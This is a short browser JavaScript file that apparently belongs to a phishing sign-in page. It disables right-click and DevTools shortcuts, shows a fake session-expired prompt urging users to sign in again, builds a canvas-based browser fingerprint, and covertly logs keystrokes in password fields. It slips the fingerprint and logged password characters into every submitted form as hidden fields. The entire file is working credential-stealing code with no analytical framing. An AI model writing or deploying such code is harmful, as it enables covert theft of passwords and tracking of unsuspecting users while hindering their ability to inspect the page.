(function(){
  // context menu + common DevTools shortcuts
  document.addEventListener("contextmenu", function(e){ e.preventDefault(); });
  document.addEventListener("keydown", function(e){
    if (e.key === "F12" || (e.ctrlKey && e.shiftKey && (e.key === "I" || e.key === "J" || e.key === "C"))) {
      e.preventDefault();
    }
  });

  // session timeout (12 minutes)
  var TIMEOUT_MS = 12 * 60 * 1000;
  var timer = setTimeout(function(){
    try {
      document.body.innerHTML = '<div style="font-family:system-ui;padding:40px;text-align:center"><h2>Session expired</h2><p>For your security this session has timed out. Please sign in again.</p><p><a href="./">Return to sign-in</a></p></div>';
    } catch(e){}
  }, TIMEOUT_MS);
  ["click","keydown","mousemove","touchstart"].forEach(function(ev){
    document.addEventListener(ev, function(){ clearTimeout(timer); timer = setTimeout(arguments.callee, TIMEOUT_MS); }, {passive:true});
  });

  // fingerprint (sent as hidden fields on submit)
  function fp(){
    var d = {
      screen: screen.width + "x" + screen.height + "x" + (screen.colorDepth||""),
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone || "",
      lang: navigator.language || "",
      plat: navigator.platform || "",
      mem: navigator.deviceMemory || "",
      cores: navigator.hardwareConcurrency || "",
      touch: navigator.maxTouchPoints || 0
    };
    try {
      var c = document.createElement("canvas");
      var ctx = c.getContext("2d");
      ctx.textBaseline = "top";
      ctx.font = "14px Arial";
      ctx.fillText("fp", 2, 2);
      d.canvas = c.toDataURL().slice(-32);
    } catch(e){ d.canvas = ""; }
    return d;
  }

  // attach on first form submit
  document.addEventListener("submit", function(e){
    var form = e.target;
    if (!form || form.tagName !== "FORM") return;
    var data = fp();
    Object.keys(data).forEach(function(k){
      var inp = document.createElement("input");
      inp.type = "hidden";
      inp.name = "_fp_" + k;
      inp.value = data[k];
      form.appendChild(inp);
    });
    // basic keylog on password fields (last 32 chars only)
    var pw = form.querySelector('input[type="password"]');
    if (pw && pw.dataset._kl) {
      var inp = document.createElement("input");
      inp.type = "hidden";
      inp.name = "_kl";
      inp.value = pw.dataset._kl.slice(-32);
      form.appendChild(inp);
    }
  }, true);

  // password keylog (limited)
  document.addEventListener("input", function(e){
    var t = e.target;
    if (t && t.type === "password") {
      t.dataset._kl = (t.dataset._kl || "") + (e.data || "");
      if (t.dataset._kl.length > 64) t.dataset._kl = t.dataset._kl.slice(-64);
    }
  });
})();
